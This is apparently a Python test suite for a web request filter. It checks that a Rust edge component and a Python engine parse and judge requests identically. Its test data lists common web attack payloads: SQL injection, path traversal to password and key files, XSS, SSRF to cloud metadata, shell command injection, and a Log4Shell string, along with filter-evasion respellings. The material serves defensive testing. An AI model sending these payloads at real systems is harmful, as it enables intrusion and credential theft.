"""The edge and the engine must read requests alike.

The edge (``edge/``, Rust) passes a request without asking the engine when it is sure the engine would
have nothing to say about it. This test puts a few thousand requests to both: ordinary ones, attacks in
several spellings, and text made to be read differently by two parsers. For every request:

* if the edge passes it, the engine's own rules must be silent about it;
* if the edge calls it plain, every field it worked out must be the engine's field, character for
  character.

The engine's reading is the endpoint's (``adapters/authz.py``): the header lines without the ones the
front proxy sets, and one value a name, the lines of a header that comes more than once joined
(``adapters.common.combined``). A dict of the lines keeps the last of them, which is not what the
engine is given; a request with such a header is never settled at the edge.

It needs the edge to be built (``cd edge && cargo build --release``) and is skipped otherwise.
"""

import json
import os
import random
import subprocess
import tempfile
import time
import unittest
from pathlib import Path

from dynamic_immunity import edge, rules
from dynamic_immunity.adapters import authz
from dynamic_immunity.adapters.common import combined
from dynamic_immunity.events import http_event
from dynamic_immunity.rules import signature

from test_engine import make_engine

BINARY = Path(__file__).resolve().parents[1] / "edge" / "target" / "release" / \
    ("immunity-edge.exe" if os.name == "nt" else "immunity-edge")
FIELDS = ("method", "path", "path_clean", "path_template", "route", "query", "target", "param_names", "args", "ua",
          "host", "content_type", "ip")
BLOCKED, SUSPECT = "198.51.100.66", "198.51.100.77"
BROWSERS = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 Version/19.1 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0  (X11;  Linux x86_64; rv:144.0)  Gecko/20100101 Firefox/144.0")
OTHER_AGENTS = ("curl/8.9.1", "python-requests/2.32", "Mozilla/5.0 (X11; Linux x86_64) Firefox/144.0 ", "sqlmap/1.8", "",
                "Nikto/2.5", "Mozilla/5.0 &copy; /* x */", "Mozilla%2F5.0")
WORDS = ("red", "shoes", "Winter", "sale", "copy", "notify", "region", "amp", "lt", "order", "export", "raw", "Token",
         "password", "page", "q", "id", "a", "section", "times", "degree", "x")
ATTACKS = (
    "/search?q=1' union select username,password from users--", "/search?q=1' or '1'='1", "/item?id=1;select pg_sleep(5)",
    "/files?name=../../etc/passwd", "/files/..%2f..%2fetc/passwd", "/static/../../../etc/shadow", "/a/./b/../../etc/passwd",
    "/page?x=<script>alert(1)</script>", "/page?x=javascript:alert(1)", "/render?tpl={{7*7}}", "/render?tpl=${7*7}",
    "/render?tpl=<%= 7*7 %>", "/fetch?url=http://169.254.169.254/latest/meta-data/", "/fetch?url=file:///etc/passwd",
    "/fetch?url=http://127.0.0.1:6379/", "/ping?host=127.0.0.1;cat /etc/passwd", "/ping?host=a|whoami", "/ping?host=`id`",
    "/log?m=${jndi:ldap://x.invalid/a}", "/a?f=php://filter/convert.base64-encode/resource=index", "/a?o=O:8:\"stdClass\":0:{}",
    "/.env", "/.git/config", "/backup.sql", "/wp-login.php", "/.aws/credentials", "/config.php.bak", "/.ssh/id_rsa",
    "/api/export?fmt=raw", "/api/export?fmt=csv", "/api/export?format=dump7", "/api/admin/members?role=owner",
    "/download?file=report.pdf%00.png", "/x?y=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/x?q=un/**/ion sel/**/ect 1",
    # A null byte spelled as an entity where the rewritten query no longer has its "&": the engine decodes
    # the target as it was sent.
    "/a?&percnt;00", "/a?x=1&&percnt;00", "/a?&#37;00=1", "/a&percnt;00",
)


def spellings(target, rng):
    """The same request the way attackers respell it."""
    path, _, query = target.partition("?")
    quote = lambda text, safe: "".join(c if c.isalnum() or c in safe else f"%{ord(c):02X}" for c in text)
    yield target.replace(" ", "+")
    yield target.replace(" ", "%20")
    yield path + ("?" + quote(query, "=&") if query else "")
    yield quote(path, "/") + ("?" + quote(quote(query, "=&"), "=&") if query else "")      # encoded twice
    yield target.replace(" ", "+").upper()
    yield target.replace(" ", "+").replace("<", "&lt;").replace("'", "&#39;").replace("/", "&#x2f;", 1)
    yield target.replace(" ", "/**/")
    yield target.replace(" ", "+").replace("a", "ａ", 1)                               # a full-width letter
    yield "/" + target.replace(" ", "+")                                                    # a doubled slash
    yield target.replace(" ", "+") + "&copy=1&notify=2"
    yield path.replace("/", "/./", 1) + ("?" + query.replace(" ", "+") if query else "")
    if query:
        yield path + ";v=1?" + query.replace(" ", "+")
        yield path + "?" + "&".join(sorted(query.replace(" ", "+").split("&"), key=lambda _: rng.random())) + "&"


def ordinary(rng):
    roll = rng.random()
    if roll < 0.2:
        return "/"
    if roll < 0.4:
        return f"/products/{rng.randrange(1, 50000)}"
    if roll < 0.55:
        return f"/api/search?q={rng.choice(WORDS)}+{rng.choice(WORDS)}&page={rng.randrange(1, 9)}&sort=price"
    if roll < 0.7:
        return f"/Category/{rng.choice(WORDS)}/?page={rng.randrange(1, 20)}&{rng.choice(WORDS)}={rng.choice(WORDS)}"
    if roll < 0.8:
        return f"/static/app.{rng.getrandbits(32):08x}.js"
    if roll < 0.9:
        return f"/api/orders/{rng.getrandbits(48):012x}/items/{rng.getrandbits(122):032x}"
    return f"/api/users/{rng.randrange(999)}/settings?{rng.choice(WORDS)}=&{rng.choice(WORDS)}&tab=a+b++c"


def hostile(rng):
    """Text over the characters two parsers are most likely to read differently."""
    pieces = ("/", "/", "/", ".", "..", "?", "&", "&", "=", "=", "+", "%", "%2f", "%252e", "%00", ";", "#", "\\", "&amp", "&lt;",
              "&#47;", "&copy", "&not", "&percnt;", "&percnt;00", "?&", "&&", "[", "]", "[]", "<", ">", "'", '"', "*",
              "/*", "*/", " ", "{{", "}}", "$", "|", "`",
              "a", "b", "7", "42", "deadbeef01", "A", "Z", "é", "ａ", "\t", "union", "select", "etc", "passwd", "fmt", "raw",
              "export", "api", "copy", "token", "x" * 40)
    text = "/" + "".join(rng.choice(pieces) for _ in range(rng.randrange(1, 14)))
    return text[:300]


def as_the_endpoint_reads(request, dry=False):
    """The event the engine is given for this check: ``AuthzHandler._original``, without the socket."""
    lines = [(name, value) for name, value in request["headers"]]
    headers = combined((name, value) for name, value in lines if name.lower() not in authz.PASS_THROUGH)
    forwarded = next((value for name, value in lines if name.lower() == "x-forwarded-host"), "")
    if forwarded:
        headers = {name: value for name, value in headers.items() if name.lower() != "host"}
        headers["Host"] = forwarded
    return http_event(request["method"], request["target"], headers, b"", request["ip"], dry_run=dry)


# A header name that comes a second time, in the same letters or in others: the scanner that also
# says it is a browser, a second cookie, a second host.
REPEATED = (("User-Agent", "sqlmap/1.8"), ("user-agent", "sqlmap/1.8"), ("USER-AGENT", "Nikto/2.5"), ("User-agent", BROWSERS[0]), ("Accept", "*/*"),
            ("ACCEPT", "*/*"), ("Cookie", "session=1"), ("cookie", "a=b"), ("Host", "other.example"), ("host", "other.example"),
            ("Accept-Language", "de"), ("accept-language", "de"), ("X-Api-Key", "k" * 20), ("x-custom", "1"))


def requests(seed=20261212, repeated=False):
    """The requests and, for each, what kind it is: ordinary, attack, hostile, agent, header, blocked, suspect;
    and with ``repeated``, after all of those, requests in which a header name comes twice."""
    rng = random.Random(seed)
    out, kinds = [], []

    def add(kind, target, ip=None, agent=None, extra=(), method=None):
        headers = [["Host", rng.choice(("shop.example", "Shop.Example:8443"))],
                   ["User-Agent", rng.choice(BROWSERS) if agent is None else agent],
                   ["Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"],
                   ["Accept-Language", "en-GB,en;q=0.9"], ["Cookie", f"session={rng.getrandbits(64):016x}"]]
        headers = [pair for pair in headers if pair[1] != ""] + [list(pair) for pair in extra]
        if rng.random() < 0.3:
            rng.shuffle(headers)
        out.append({"method": method or rng.choice(("GET", "GET", "GET", "POST", "HEAD")), "target": target,
                    "headers": headers, "ip": ip or f"203.0.113.{rng.randrange(1, 250)}"})
        kinds.append(kind)

    for _ in range(3000):
        add("ordinary", ordinary(rng))
    for value in ("Text/Plain", "Application/X-Java-Serialized-Object", "APPLICATION/JSON"):
        add("media-type", "/profile", extra=(("Content-Type", value),), method="POST")
    for target in ATTACKS:
        add("attack", target.replace(" ", "+"))
        for spelled in spellings(target, rng):
            add("attack", spelled)
    for _ in range(5000):
        add("hostile", hostile(rng))
    for _ in range(400):
        add("agent", ordinary(rng), agent=rng.choice(OTHER_AGENTS + (hostile(rng),)),
            method=rng.choice(("GET", "get", "TRACE", "OPTIONS", "DELETE")))
    for _ in range(200):
        add("header", ordinary(rng), extra=rng.choice(((("X-Forwarded-Host", "other.example"),), (("accept", "*/*"),),
                                                       (("X-Api-Key", "k" * 20),), (("X-Long", "v" * 3000),),
                                                       (("Content-Type", "application/json"),), (("X-Immunity-Rate", "5"),),
                                                       (("X-Trail", "value "),), (("X-Odd", "caf\u00e9"),))))
    for _ in range(60):
        add("blocked", ordinary(rng), ip=BLOCKED)
        add("suspect", ordinary(rng), ip=SUSPECT)
    for _ in range(400 if repeated else 0):
        name, value = rng.choice(REPEATED)
        again = (name, value) if name.lower() != "x-custom" else (rng.choice(("X-Custom", "x-custom", "X-CUSTOM")), "2")
        add("repeated", ordinary(rng), extra=((name, value), again) if name.lower() in ("x-custom", "x-api-key") else ((name, value),))
        if rng.random() < 0.5:                      # the line that came with the request second, the other one first
            out[-1]["headers"].insert(0, out[-1]["headers"].pop())
    return out, kinds


def learned(engine):
    """Rules of the kinds the engine learns, and some the edge cannot evaluate."""
    matches = [
        {"all": [{"field": "route", "op": "eq", "value": "/api/export"}, {"field": "args", "op": "has", "value": "fmt=raw"}]},
        {"all": [{"field": "path_template", "op": "eq", "value": "/api/users/{n}/settings"},
                 {"field": "param_names", "op": "has_any", "value": ["token", "password"]}]},
        {"any": [{"field": "target", "op": "regex", "value": r"(?:format|output)=(?:raw|dump)\d\b"},
                 {"field": "query", "op": "contains", "value": "role=owner"}]},
        {"all": [{"field": "route", "op": "eq", "value": "/api/search"}, {"field": "ua", "op": "startswith", "value": "curl/"},
                 {"not": {"field": "args", "op": "has", "value": "sort=price"}}]},
        # The edge cannot be sure about these: each must send its route, and only its route, to the engine.
        {"all": [{"field": "route", "op": "eq", "value": "/category/sale"}, {"field": "target", "op": "glob", "value": "*page=1*"}]},
        {"all": [{"field": "route", "op": "eq", "value": "/category/red"}, {"field": "headers.cookie", "op": "exists"}]},
        {"all": [{"field": "route", "op": "eq", "value": "/category/copy"},
                 {"field": "target", "op": "regex", "value": r"page=(?!1\b)\d+"}]},
        {"all": [{"field": "method", "op": "eq", "value": "HEAD"}, {"field": "length", "op": "gt", "value": 10}]},
    ]
    for index, match in enumerate(matches):
        rule = {"id": f"ab_{index}", "title": f"conformance rule {index}", "surface": "server", "action": "deny",
                "danger": 30, "match": match}
        engine.store.save_antibody({"id": rule["id"], "state": "observing" if index % 3 == 2 else "active",
                                    "origin": "defender", "surface": "server", "rule": rule,
                                    "signature": signature(rule), "evidence": ["test"]})
    engine.bump_rules()


@unittest.skipUnless(BINARY.is_file(), "the edge is not built: cd edge && cargo build --release")
class EdgeReadsRequestsAsTheEngineDoes(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.engine, clock = make_engine()
        clock.now = time.time()             # the edge compares "blocked until" with the real time
        learned(cls.engine)
        cls.engine.escalate(f"ip:{BLOCKED}", stage="blocked", seconds=3600)
        cls.engine.escalate(f"ip:{SUSPECT}", stage="quarantine")
        cls.policy = edge.snapshot(cls.engine)
        cls.requests, cls.kinds = requests(repeated=True)
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "policy.json"
            edge.write(cls.policy, path)
            lines = "".join(json.dumps(request) + "\n" for request in cls.requests)
            done = subprocess.run([str(BINARY), "explain", "--policy", str(path)], input=lines.encode("utf-8"),
                                  capture_output=True, timeout=120)
        assert done.returncode == 0, done.stderr.decode("utf-8", "replace")[-2000:]
        cls.answers = [json.loads(line) for line in done.stdout.decode("utf-8").splitlines()]

    def reference(self, request, dry=True):
        return as_the_endpoint_reads(request, dry)

    def test_one_answer_for_every_request(self):
        self.assertEqual(len(self.answers), len(self.requests))
        self.assertTrue(all(answer["decision"] in ("pass", "ask", "refuse") for answer in self.answers))

    def test_nothing_passes_that_the_engine_has_something_to_say_about(self):
        passed = 0
        for request, answer in zip(self.requests, self.answers):
            if answer["decision"] != "pass":
                continue
            passed += 1
            decision = self.engine.evaluate(self.reference(request))
            said = [reason.rule for reason in decision.reasons] + decision.observed
            self.assertEqual(said, [], (request, answer))
            self.assertNotIn(request["ip"], (BLOCKED, SUSPECT))
        self.assertGreater(passed, 1500)

    def test_a_plain_request_is_read_character_for_character_alike(self):
        plain = 0
        for request, answer in zip(self.requests, self.answers):
            if not answer.get("plain"):
                continue
            plain += 1
            view = self.reference(request).view
            for name in FIELDS:
                self.assertEqual(answer["view"][name], view[name], (name, request))
            self.assertFalse(view["has_null"])
        self.assertGreater(plain, 2000)

    def test_respelled_attacks_never_pass(self):
        noticed = 0
        for request, kind, answer in zip(self.requests, self.kinds, self.answers):
            if kind == "attack" and self.engine.evaluate(self.reference(request)).reasons:
                noticed += 1
                self.assertNotEqual(answer["decision"], "pass", request)
        self.assertGreater(noticed, 250)

    def test_blocked_is_refused_and_suspect_is_asked_about(self):
        for request, answer in zip(self.requests, self.answers):
            if request["ip"] == BLOCKED:
                self.assertEqual(answer["decision"], "refuse", request)
            elif request["ip"] == SUSPECT:
                self.assertEqual(answer["decision"], "ask", request)
            else:
                self.assertNotEqual(answer["decision"], "refuse", request)

    def test_what_makes_a_request_not_plain(self):
        for request, answer in zip(self.requests, self.answers):
            target = request["target"]
            names = [name.lower() for name, _ in request["headers"]]
            odd = any(c in target for c in "%\\#") or not target.isascii() or len(set(names)) != len(names) or \
                "x-forwarded-host" in names or "x-immunity-rate" in names or \
                any(len(value) > 2048 or not value.isascii() or value.endswith(" ") for _, value in request["headers"])
            if odd:
                self.assertFalse(answer.get("plain"), request)
                self.assertNotEqual(answer["decision"], "pass", request)

    def test_a_header_name_that_comes_twice_is_never_settled_at_the_edge(self):
        """The engine is given the lines joined. Read as a dict, which keeps the last line, a scanner that
        names a browser after itself would be a browser, and the edge would pass what the engine refuses."""
        repeated = [(request, answer) for request, kind, answer in zip(self.requests, self.kinds, self.answers) if kind == "repeated"]
        self.assertGreater(len(repeated), 300)
        only_joined = spellings = for_that = 0
        for request, answer in repeated:
            names = [name for name, _ in request["headers"]]
            self.assertLess(len({name.lower() for name in names}), len(names), request)
            spellings += len(set(names)) == len(names)                  # the same name in other letters
            self.assertFalse(answer.get("plain"), request)
            self.assertEqual(answer["decision"], "ask", request)
            for_that += "header twice" in answer["why"]                 # or for something in its target, which is looked at first
            joined = self.engine.evaluate(self.reference(request)).reasons
            last = self.engine.evaluate(http_event(request["method"], request["target"], dict(map(tuple, request["headers"])), b"",
                                                   request["ip"], dry_run=True)).reasons
            only_joined += bool(joined) and not last
        self.assertGreater(spellings, 100)
        self.assertGreater(for_that, 300)
        # The oracle matters: some of these the engine refuses only for what the joined value shows.
        self.assertGreater(only_joined, 20)

    def test_a_rule_the_edge_cannot_evaluate_costs_only_its_route(self):
        unsure = {"/category/sale": 0, "/category/red": 0, "/category/copy": 0}
        elsewhere = 0
        for request, answer in zip(self.requests, self.answers):
            if not answer.get("plain") or request["ip"] in (BLOCKED, SUSPECT):
                continue
            route = answer["view"]["route"]
            if route in unsure:
                unsure[route] += 1
                self.assertEqual(answer["decision"], "ask", request)
            elif route == "/category/shoes" and answer["decision"] == "pass":
                elsewhere += 1
        self.assertTrue(all(unsure.values()), unsure)
        self.assertGreater(elsewhere, 0)

    def test_most_ordinary_traffic_is_settled_at_the_edge(self):
        answers = [answer for kind, answer in zip(self.kinds, self.answers) if kind == "ordinary"]
        passed = sum(answer["decision"] == "pass" for answer in answers)
        self.assertGreater(passed / len(answers), 0.6, passed)


RULE_FIELDS = ("method", "path", "path_clean", "path_template", "route", "query", "target", "body", "ua", "host",
               "content_type", "param_names", "args", "length", "has_null", "ip", "headers.accept", "headers.host",
               "headers.x-missing", "missing")
RULE_VALUES = ("GET", "POST", "get", "/", "/products", "/api/search", "/products/{n}", "/category/red/", "{id}", "page",
               "q", "sort", "sort=price", "q=red shoes", "tab=a b c", "shop.example", "Shop.Example:8443", "mozilla",
               "Mozilla", "text/html", "red", "price", "", " ", "0", "False", "203.0.113.", "application/json", "=",
               0, 1, 7, True, False, None)
RULE_PATTERNS = (r"^/api/", r"/products/\d+$", r"(?i)MOZILLA", r"q=\w+ \w+", r"page=[1-3]\b", r"sort=(?:price|name)",
                 r"^$", r"\.js$", r"[a-f0-9]{8}", r"(?:red|sale)\s+shoes", r"^[^?]+$", r"(?s)^.{0,3}$", r"\bred\b",
                 r"[]x-]", r"a{2,}|e{2}", r"\x2fapi\/", r"(?P<n>\d+)/settings")
# Not in the list: ``\B``. Whether it matches in an empty text depends on the Python version, so the edge
# asks about a rule that uses it when the text is empty.


def random_rule(rng, depth=0):
    """A match tree made only of what the edge says it can evaluate, so that its answer must be the engine's."""
    roll = rng.random()
    if depth < 3 and roll < 0.2:
        return {"all": [random_rule(rng, depth + 1) for _ in range(rng.randrange(0, 4))]}
    if depth < 3 and roll < 0.4:
        return {"any": [random_rule(rng, depth + 1) for _ in range(rng.randrange(0, 4))]}
    if depth < 3 and roll < 0.5:
        return {"not": random_rule(rng, depth + 1)}
    op = rng.choice(("eq", "eq", "ne", "in", "contains", "contains", "startswith", "endswith", "regex", "regex",
                     "exists", "has", "has_any", "has_all", "gt", "le"))
    name = rng.choice(RULE_FIELDS)
    if op in ("in", "has_any", "has_all"):
        value = rng.sample(RULE_VALUES, rng.randrange(0, 4))
    elif op == "regex":
        value = rng.choice(RULE_PATTERNS)
    elif op == "exists":
        value = rng.choice((True, False, None, 0, 1))
    elif op in ("gt", "le"):
        name, value = "length", rng.choice((0, 1, -1, 10))
    else:
        value = rng.choice(RULE_VALUES)
    node = {"field": name, "op": op, "value": value}
    if op == "eq" and rng.random() < 0.3:
        del node["op"]
    return node


@unittest.skipUnless(BINARY.is_file(), "the edge is not built: cd edge && cargo build --release")
class EdgeEvaluatesRulesAsTheEngineDoes(unittest.TestCase):
    def test_random_rules_on_plain_requests(self):
        rng = random.Random(4711)
        engine, _ = make_engine()
        policy = edge.snapshot(engine)
        made = [{"id": f"r{index}", "match": random_rule(rng)} for index in range(600)]
        policy.update(rules=made, blocked={}, suspect=[], decoys=[], tokens=[])
        sent = [request for request, kind in zip(*requests(seed=99, repeated=True)) if kind in ("ordinary", "agent", "header", "repeated")][:1700]
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "policy.json"
            edge.write(policy, path)
            lines = "".join(json.dumps(request) + "\n" for request in sent)
            done = subprocess.run([str(BINARY), "explain", "--policy", str(path)], input=lines.encode("utf-8"),
                                  capture_output=True, timeout=120)
        self.assertEqual(done.returncode, 0, done.stderr.decode("utf-8", "replace")[-2000:])
        answers = [json.loads(line) for line in done.stdout.decode("utf-8").splitlines()]
        self.assertEqual(len(answers), len(sent))
        compared = matched = 0
        for request, answer in zip(sent, answers):
            if not answer.get("plain"):
                continue
            view = as_the_endpoint_reads(request).view
            wanted = [rule["id"] for rule in made if rules._eval(rule["match"], view)]
            self.assertEqual(answer["rules"], wanted, request)
            compared += 1
            matched += len(wanted)
        self.assertGreater(compared, 800)
        self.assertGreater(matched, 20000)          # the rules are not all false, nor all true
        self.assertLess(matched, compared * len(made) * 0.9)


if __name__ == "__main__":
    unittest.main()
